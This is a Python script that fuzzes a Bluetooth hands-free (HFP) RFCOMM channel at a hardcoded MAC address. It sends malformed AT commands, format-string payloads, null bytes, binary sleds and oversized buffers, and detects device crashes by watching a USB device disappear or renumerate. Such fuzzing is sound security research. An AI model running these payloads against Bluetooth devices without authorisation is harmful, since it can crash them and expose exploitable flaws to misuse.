#!/usr/bin/env python3
"""
Targeted HFP RFCOMM fuzzer with USB crash detection.
Monitors USB device (05ac:12a8) to detect device crashes/reboots.
"""

import os
import re
import subprocess
import time
from datetime import datetime, timezone

MAC = os.environ.get("TARGET_MAC", "14:85:54:03:1F:B7")
HFP_CHANNEL = 7
DEV = "/dev/rfcomm0"
HCI = "hci0"
OUTDIR = os.environ.get("OUTDIR", "/home/nigel/autopro")
LOG_PATH = os.path.join(OUTDIR, "rfcomm-hfp-fuzz.log")
USB_VID_PID = "05ac:12a8"

os.makedirs(OUTDIR, exist_ok=True)


def log(msg):
    stamp = datetime.now(timezone.utc).isoformat()
    line = "[{}] {}".format(stamp, msg)
    print(line, flush=True)
    with open(LOG_PATH, "a", encoding="utf-8") as f:
        f.write(line + "\n")


def check_usb_device():
    """Check if target USB device is present. Returns (present, device_num)."""
    try:
        out = subprocess.check_output(["lsusb"], text=True)
        for line in out.splitlines():
            if USB_VID_PID in line:
                match = re.search(r"Device (\d+):", line)
                dev_num = match.group(1) if match else "?"
                return True, dev_num
        return False, None
    except:
        return False, None


def wait_for_usb_device(timeout=30):
    """Wait for USB device to reappear after crash."""
    start = time.time()
    while time.time() - start < timeout:
        present, dev_num = check_usb_device()
        if present:
            return True, dev_num, time.time() - start
        time.sleep(0.5)
    return False, None, timeout


def release_rfcomm():
    subprocess.run(["rfcomm", "release", HCI], capture_output=True)
    time.sleep(0.2)


def connect_hfp():
    """Connect to HFP channel, return process handle."""
    release_rfcomm()
    # Ensure ACL link
    subprocess.run(["hcitool", "cc", MAC], capture_output=True, timeout=5)
    time.sleep(0.3)

    try:
        proc = subprocess.Popen(
            ["rfcomm", "connect", HCI, MAC, str(HFP_CHANNEL)],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
        )
        for _ in range(30):
            if os.path.exists(DEV):
                return proc
            time.sleep(0.1)
        proc.terminate()
        return None
    except Exception as e:
        log("Connect error: {}".format(e))
        return None


def disconnect(proc):
    if proc:
        proc.terminate()
        try:
            proc.wait(timeout=2)
        except:
            proc.kill()
    release_rfcomm()


def gen_hfp_payloads():
    """Generate HFP-specific fuzz payloads."""
    payloads = []

    # === Valid AT commands (baseline) ===
    payloads.append((b"AT\r\n", "basic AT"))
    payloads.append((b"AT+BRSF=0\r\n", "features query"))
    payloads.append((b"AT+CIND?\r\n", "indicator query"))
    payloads.append((b"AT+CIND=?\r\n", "indicator test"))
    payloads.append((b"AT+CMER=3,0,0,1\r\n", "enable indicators"))
    payloads.append((b"AT+CHLD=?\r\n", "call hold test"))
    payloads.append((b"AT+CLIP=1\r\n", "caller ID enable"))
    payloads.append((b"AT+VGS=15\r\n", "speaker volume"))
    payloads.append((b"AT+VGM=15\r\n", "mic volume"))

    # === Malformed AT commands ===
    payloads.append((b"AT+\r\n", "truncated cmd"))
    payloads.append((b"AT+BRSF=\r\n", "missing param"))
    payloads.append((b"AT+BRSF=-1\r\n", "negative param"))
    payloads.append((b"AT+BRSF=99999999999999999999\r\n", "huge number"))
    payloads.append((b"AT+BRSF=AAAA\r\n", "string instead of int"))
    payloads.append((b"AT+" + b"A" * 100 + b"\r\n", "long cmd name"))
    payloads.append((b"AT+" + b"A" * 500 + b"\r\n", "very long cmd name"))
    payloads.append((b"AT+" + b"A" * 1000 + b"\r\n", "1K cmd name"))
    payloads.append((b"AT+BRSF=" + b"9" * 100 + b"\r\n", "100 digit number"))
    payloads.append((b"AT+BRSF=" + b"9" * 500 + b"\r\n", "500 digit number"))

    # === Format string attacks ===
    payloads.append((b"AT+BRSF=%n%n%n%n\r\n", "format %n"))
    payloads.append((b"AT+BRSF=%s%s%s%s\r\n", "format %s"))
    payloads.append((b"AT+BRSF=%x%x%x%x\r\n", "format %x"))
    payloads.append((b"AT+BRSF=" + b"%n" * 50 + b"\r\n", "many %n"))

    # === Null bytes ===
    payloads.append((b"AT+BRSF=0\x00\r\n", "null in param"))
    payloads.append((b"AT\x00+BRSF=0\r\n", "null after AT"))
    payloads.append((b"\x00AT+BRSF=0\r\n", "null prefix"))
    payloads.append((b"AT+BRSF=0\r\n\x00" * 10, "null suffix"))

    # === Missing terminators ===
    payloads.append((b"AT+BRSF=0", "no CRLF"))
    payloads.append((b"AT+BRSF=0\r", "CR only"))
    payloads.append((b"AT+BRSF=0\n", "LF only"))
    payloads.append((b"AT+BRSF=0\r\n" * 100, "repeated cmd"))

    # === Binary garbage ===
    payloads.append((b"\xff" * 64, "0xFF sled 64"))
    payloads.append((b"\xff" * 256, "0xFF sled 256"))
    payloads.append((b"\xff" * 1024, "0xFF sled 1K"))
    payloads.append((b"\x00" * 64, "null sled 64"))
    payloads.append((b"\x00" * 256, "null sled 256"))
    payloads.append((b"\x00" * 1024, "null sled 1K"))
    payloads.append((bytes(range(256)), "byte range"))
    payloads.append((os.urandom(64), "random 64"))
    payloads.append((os.urandom(256), "random 256"))
    payloads.append((os.urandom(1024), "random 1K"))
    payloads.append((os.urandom(4096), "random 4K"))
    payloads.append((os.urandom(8192), "random 8K"))

    # === Large payloads ===
    payloads.append((b"A" * 1024, "A*1024"))
    payloads.append((b"A" * 4096, "A*4096"))
    payloads.append((b"A" * 8192, "A*8192"))
    payloads.append((b"A" * 16384, "A*16384"))
    payloads.append((b"AT+BRSF=" + b"A" * 4096 + b"\r\n", "huge AT param"))

    # === Edge cases from previous fuzz ===
    # Payload 11 (64 bytes), 20 (4096), 26 (11 bytes), 32 (4 bytes) caused issues
    payloads.append((b"X" * 64, "64 bytes (triggered before)"))
    payloads.append((b"X" * 4096, "4096 bytes (triggered before)"))
    payloads.append((b"AT+CIND?\r\n", "11 bytes CIND (triggered before)"))
    payloads.append((b"XXXX", "4 bytes (triggered before)"))

    return payloads


def fuzz_hfp():
    """Run HFP fuzz with USB crash detection."""
    log("=== HFP Targeted Fuzz with USB Crash Detection ===")
    log("Target: {} CH {}".format(MAC, HFP_CHANNEL))
    log("USB device: {}".format(USB_VID_PID))

    # Check initial USB state
    present, dev_num = check_usb_device()
    if not present:
        log("WARNING: USB device not found initially!")
    else:
        log("USB device present: Device {}".format(dev_num))

    payloads = gen_hfp_payloads()
    log("Generated {} payloads".format(len(payloads)))

    crashes = []
    io_errors = []

    proc = connect_hfp()
    if not proc:
        log("Initial connection failed!")
        return

    try:
        fd = os.open(DEV, os.O_RDWR | os.O_NONBLOCK)
    except OSError as e:
        log("Failed to open {}: {}".format(DEV, e))
        disconnect(proc)
        return

    for idx, (payload, desc) in enumerate(payloads):
        # Check USB before each payload
        usb_before, dev_before = check_usb_device()

        try:
            written = os.write(fd, payload)
            log("[{}] '{}': sent {}/{} bytes".format(idx, desc, written, len(payload)))
            time.sleep(0.1)

            # Try to read response
            try:
                resp = os.read(fd, 1024)
                if resp:
                    log("[{}] recv: {!r}".format(idx, resp[:80]))
            except BlockingIOError:
                pass
            except OSError as e:
                if e.errno != 11:  # Not EAGAIN
                    raise

        except (BrokenPipeError, OSError) as e:
            log("[{}] '{}': ERROR - {}".format(idx, desc, e))
            io_errors.append((idx, desc, str(e)))

            # Check if USB device disappeared (crash!)
            time.sleep(0.5)
            usb_after, dev_after = check_usb_device()

            if not usb_after:
                log("[{}] !!! USB DEVICE DISAPPEARED - CRASH DETECTED !!!".format(idx))
                crashes.append((idx, desc, "USB disappeared"))

                # Wait for device to come back
                log("Waiting for device to reboot...")
                came_back, new_dev, wait_time = wait_for_usb_device(timeout=60)
                if came_back:
                    log("Device rebooted after {:.1f}s (new Device {})".format(wait_time, new_dev))
                    time.sleep(3)  # Let it settle
                else:
                    log("Device did not come back after 60s!")
                    break
            elif dev_after != dev_before:
                log("[{}] !!! USB DEVICE RENUMERATED - CRASH DETECTED !!!".format(idx))
                crashes.append((idx, desc, "USB renumerated {} -> {}".format(dev_before, dev_after)))
                time.sleep(2)

            # Reconnect
            try:
                os.close(fd)
            except:
                pass
            disconnect(proc)
            time.sleep(1)

            proc = connect_hfp()
            if not proc:
                log("Reconnect failed, aborting")
                break
            try:
                fd = os.open(DEV, os.O_RDWR | os.O_NONBLOCK)
            except:
                log("Reopen failed, aborting")
                disconnect(proc)
                break

    try:
        os.close(fd)
    except:
        pass
    disconnect(proc)

    # Summary
    log("=== SUMMARY ===")
    log("Total payloads: {}".format(len(payloads)))
    log("I/O errors: {}".format(len(io_errors)))
    log("Confirmed crashes (USB): {}".format(len(crashes)))

    if crashes:
        log("CRASH DETAILS:")
        for idx, desc, reason in crashes:
            log("  [{}] '{}': {}".format(idx, desc, reason))

    if io_errors:
        log("I/O ERROR DETAILS:")
        for idx, desc, err in io_errors:
            log("  [{}] '{}': {}".format(idx, desc, err))


if __name__ == "__main__":
    fuzz_hfp()
